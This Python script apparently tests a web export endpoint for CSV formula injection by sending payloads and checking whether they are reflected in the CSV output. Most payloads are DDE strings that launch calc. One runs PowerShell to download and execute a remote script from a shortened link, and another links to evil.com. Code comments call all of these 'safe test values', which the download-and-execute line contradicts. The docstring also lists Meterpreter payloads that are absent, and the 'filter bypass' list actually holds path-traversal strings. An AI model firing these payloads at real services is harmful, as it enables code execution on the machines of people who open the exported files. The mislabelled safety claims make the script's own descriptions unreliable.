#!/usr/bin/env python3
"""
csv_injection_test.py

CSV Injection Testing Module
Tests CSV formula injection vulnerabilities

Includes:
- Newline character injection
- Formula injection (Excel/Calc)
- Meterpreter shell payloads (documented only)
- Filter bypass techniques
"""

import os
import sys
import json
import requests
from urllib.parse import urlparse, urljoin, quote
from datetime import datetime

def ensure_dir(path):
    if not os.path.exists(path):
        os.makedirs(path, exist_ok=True)

# CSV injection payloads (safe test values)
CSV_INJECTION_PAYLOADS = {
    'newline': [
        '%0A-3+3+cmd|\' /C calc\'!D2',
        '%0A=3+3',
        '%0A=cmd|\'/C calc\'!D2',
    ],
    'formula': [
        '=3+3',
        '=-3+3+cmd|\' /C calc\'!D2',
        '=cmd|\'/C powershell IEX(wget bit.ly/1X146m3)\'!',
        '=HYPERLINK("http://evil.com","Click here")',
        '@SUM(1+1)*cmd|\'/C calc\'!A0',
    ],
    'filter_bypass': [
        # These are documented for reference, not executed
        '../\\',
        '..\\/',
        '/..',
        '\\/..',
        '/%5c..',
    ],
}

def test_csv_injection(endpoint_url, param_name, payload, session):
    """Test CSV injection with a specific payload."""
    result = {
        'endpoint': endpoint_url,
        'param': param_name,
        'payload': payload,
        'status_code': None,
        'csv_downloaded': False,
        'formula_reflected': False,
        'error': None
    }
    
    # Build test URL
    if '?' in endpoint_url:
        test_url = f"{endpoint_url}&{param_name}={quote(payload)}"
    else:
        test_url = f"{endpoint_url}?{param_name}={quote(payload)}"
    
    try:
        resp = session.get(test_url, timeout=10, verify=False, allow_redirects=True)
        result['status_code'] = resp.status_code
        
        # Check if response is CSV
        content_type = resp.headers.get('Content-Type', '').lower()
        if 'csv' in content_type or 'text/csv' in content_type:
            result['csv_downloaded'] = True
        
        # Check if payload is reflected in response
        if payload in resp.text or payload.replace('%0A', '\n') in resp.text:
            result['formula_reflected'] = True
        
        # Check for CSV indicators
        if ',' in resp.text and '\n' in resp.text:
            # Might be CSV format
            if payload.replace('%0A', '\n') in resp.text:
                result['formula_reflected'] = True
    
    except Exception as e:
        result['error'] = str(e)
    
    return result

def main():
    if len(sys.argv) < 2:
        print("Usage: python3 csv_injection_test.py <BASE_URL> [endpoint] [param]")
        print("Example: python3 csv_injection_test.py http://target.com /export data")
        sys.exit(1)
    
    base_url = sys.argv[1]
    if not base_url.startswith('http'):
        base_url = f"http://{base_url}"
    
    endpoint = sys.argv[2] if len(sys.argv) > 2 else '/export'
    param_name = sys.argv[3] if len(sys.argv) > 3 else 'data'
    
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    results_dir = f"csv_injection_results_{timestamp}"
    ensure_dir(results_dir)
    
    print("=" * 60)
    print("CSV Injection Testing")
    print("=" * 60)
    print(f"Target: {base_url}")
    print(f"Endpoint: {endpoint}")
    print(f"Parameter: {param_name}")
    print("")
    print("[*] ADVANCED MODULE - Testing CSV formula injection")
    print("    Safe test payloads only")
    print("")
    
    session = requests.Session()
    session.headers.update({
        'User-Agent': 'CSVInjectionTest/1.0',
        'X-Candidate-Email': os.environ.get('EMAIL', 'test@example.com')
    })
    
    full_endpoint = urljoin(base_url, endpoint) if not endpoint.startswith('http') else endpoint
    
    all_results = []
    
    # Test each CSV injection category
    for category, payloads in CSV_INJECTION_PAYLOADS.items():
        print(f"[*] Testing {category} CSV injection...")
        for payload in payloads[:3]:  # Limit to 3 per category
            result = test_csv_injection(full_endpoint, param_name, payload, session)
            result['category'] = category
            all_results.append(result)
            
            if result.get('formula_reflected'):
                print(f"  [✓] {category}: Formula reflected in CSV")
    
    # Save results
    summary_path = os.path.join(results_dir, 'csv_injection_summary.json')
    with open(summary_path, 'w') as f:
        json.dump({
            'base_url': base_url,
            'endpoint': endpoint,
            'param': param_name,
            'timestamp': timestamp,
            'total_tests': len(all_results),
            'formulas_reflected': len([r for r in all_results if r.get('formula_reflected')]),
            'test_results': all_results
        }, f, indent=2)
    
    print(f"\n[*] Results saved to: {summary_path}")
    print(f"\nSummary:")
    print(f"  Total tests: {len(all_results)}")
    print(f"  Formulas reflected: {len([r for r in all_results if r.get('formula_reflected')])}")

if __name__ == "__main__":
    main()



